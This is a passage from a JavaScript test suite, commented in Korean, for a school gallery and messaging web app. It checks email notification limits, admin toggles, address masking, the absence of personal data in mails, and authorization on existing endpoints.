  ok(EN.sheets['메시지'].d.some(row => String(row[4]).indexOf('메일이 실패해도') >= 0), '실패한 때도 시트에 글이 저장돼요');
  ok(st().err && st().msg === 1, '실패하면 숫자를 지우지 않고 오류만 적어 둬요');
  later(); up = EN.post(withMeta({ token: 'x'.repeat(32), tok: 'x'.repeat(32), name: '이올림' }, { title: '실패 중 접수' })); ok(up.ok, '메일이 실패해도 에이랩 접수 성공');
  EN.mail.fail = false;
  // 하루 한도
  const s0 = st(); s0.dayN = 50; s0.last = 0; EN.props.NOTIFY_STATE = JSON.stringify(s0);
  const n0 = EN.mail.sent.length; r = EN.post({ action: 'msgSend', token: TOKV, text: '한도 시험 글이에요' });
  ok(r.ok && EN.mail.sent.length === n0, '하루 50통을 넘기면 멈추고 접수는 성공');
  eq(EN.post({ action: 'ctlNotify', atk: A, op: 'get' }).err, '오늘 보낼 수 있는 메일 수를 다 썼어요.', '관리자 앱에 한도 안내');
  let t = EN.post({ action: 'ctlNotify', atk: A, op: 'test' }); eq([t.ok, t.error], [false, 'limit'], '한도면 시험 메일도 거절');
  const s1 = st(); s1.dayN = 0; s1.day = ''; EN.props.NOTIFY_STATE = JSON.stringify(s1);
  // 관리자 앱: 상태·끄기·시험 메일
  let g = EN.post({ action: 'ctlNotify', atk: A, op: 'get' });
  ok(g.ok && g.on === true && g.to === 'te***@school.test' && g.cap === 50 && g.gapMin === 10 && g.own === true, 'ctlNotify get: 켬 · 주소는 가려서');
  eq([EN.post({ action: 'ctlNotify', op: 'get' }).error, EN.post({ action: 'ctlNotify', atk: 'z'.repeat(48), op: 'set', on: false }).error], ['auth', 'auth'], 'ctlNotify 는 atk 필수');
  eq(EN.post({ action: 'ctlNotify', atk: A, op: 'set', on: 'no' }).error, 'range', 'on 은 참/거짓만');
  g = EN.post({ action: 'ctlNotify', atk: A, op: 'set', on: false }); ok(g.ok && g.on === false && EN.props.NOTIFY_ON === '0', '메일 알림 끄기(NOTIFY_ON=0)');
  const n1 = EN.mail.sent.length; later();
  EN.post({ action: 'msgSend', token: TOKU, text: '끈 동안 온 글이에요' }); EN.post(withMeta({ token: 'y'.repeat(32), tok: 'y'.repeat(32), name: '박올림' }, { title: '끈 동안' })); later(); EN.post({ action: 'ctlGet' });
  eq(EN.mail.sent.length, n1, '끄면 접수가 와도 메일을 안 보내요');
  g = EN.post({ action: 'ctlNotify', atk: A, op: 'set', on: true }); ok(g.on === true && EN.props.NOTIFY_ON === '1', '다시 켜기');
  t = EN.post({ action: 'ctlNotify', atk: A, op: 'test' }); ok(t.ok && t.tested === 'te***@school.test' && EN.mail.sent.length === n1 + 1 && /시험 메일/.test(EN.mail.sent[n1].subject), '시험 메일 보내기');
  EN.props.NOTIFY_EMAIL = 'school.admin@example.org'; t = EN.post({ action: 'ctlNotify', atk: A, op: 'test' }); ok(t.ok && EN.mail.sent[EN.mail.sent.length - 1].to === 'school.admin@example.org' && t.own === false, 'NOTIFY_EMAIL 이 있으면 그 주소로');
  EN.mail.fail = true; t = EN.post({ action: 'ctlNotify', atk: A, op: 'test' }); eq([t.ok, t.error], [false, 'mail'], '권한이 없으면 시험 메일은 mail 오류로 알려 줘요'); EN.mail.fail = false;
  // 편집기 권한 함수
  EN.props.NOTIFY_ON = '0'; const n2 = EN.mail.sent.length; EN.ctx.galNotifyAuthorize();
  ok(EN.mail.sent.length === n2 + 1 && EN.props.NOTIFY_ON === '1', 'galNotifyAuthorize: 시험 메일 1통 + 알림 켬');
  ok(EN.mail.sent.every(x => x.body.indexOf('김비밀') < 0 && x.body.indexOf('010-1234') < 0), '모든 메일에 개인정보가 없어요');
}

/* ═════ 4. 기존 동작 ═════ */
section('기존 엔드포인트는 그대로');
r = post({ action: 'noteList' }); ok(r.ok && Array.isArray(r.notes), 'noteList');
r = post({ action: 'msgHello', token: 'g'.repeat(32), name: '3반', kind: 'class' }); ok(r.ok && r.name === '3반', 'msgHello');
r = post({ action: 'msgAdminList', atk }); ok(r.ok && Array.isArray(r.msgs), 'msgAdminList');
r = post({ action: 'add', pin: 'bad', row: {} }); eq([r.ok, r.error], [false, 'pin'], '안내 추가는 여전히 관리자 PIN');
r = post({ action: 'galleryNope' }); eq([r.ok, r.error], [false, 'action'], '모르는 gallery 동작은 거절');
r = JSON.parse(E.ctx.doGet({ parameter: { mode: 'student' } }).getContent()); ok(r.ok === true || r.error, 'doGet(학생용)이 예외 없이 응답');
// PIN 잠금
const E2 = makeEnv(); E2.props.ADMIN_PIN = '987654'; // TEACHER_PIN 속성이 없어도 올리기·내 작품은 동작
r = E2.post(base()); ok(r.ok === true, 'TEACHER_PIN 속성이 없어도 올리기 가능');
r = E2.post({ action: 'galleryMine', token: TOK }); ok(r.ok && r.items.length === 1, 'PIN 없이 내 작품 조회(기기 열쇠 기준)');
r = E2.post({ action: 'galleryMine', token: TOK2 }); ok(r.ok && r.items.length === 0, '다른 기기 열쇠로는 목록이 비어 있어요');
let capErr = null; for (let i = 0; i < 12; i++) { const E3 = E2; const tk = String.fromCharCode(99 + (i % 20)).repeat(32); const x = E3.post(base({ token: tk, tok: tk })); if (x.error === 'limit') capErr = x; }
ok(capErr && /같은 이름/.test(capErr.message), '같은 이름으로 대기 10건을 넘으면 limit');
let aerr = 0; for (let i = 0; i < 3; i++) { const x = E2.post({ action: 'galleryApprove', id: 'g-x', atk: 'bad' }); if (!x.ok) aerr++; }
ok(aerr === 3, '승인은 여전히 관리자 열쇠가 있어야 해요');

console.log('\n통과 ' + pass + ' · 실패 ' + fail);
if (process.argv[2] === '--write-scaffold') { const d = process.argv[3]; fs.writeFileSync(path.join(d, 'rules.json'), vm.runInContext('GAL_DEFAULT_RAW', C0)); console.log('rules.json 을 썼어요: ' + d); }
process.exit(fail ? 1 : 0);
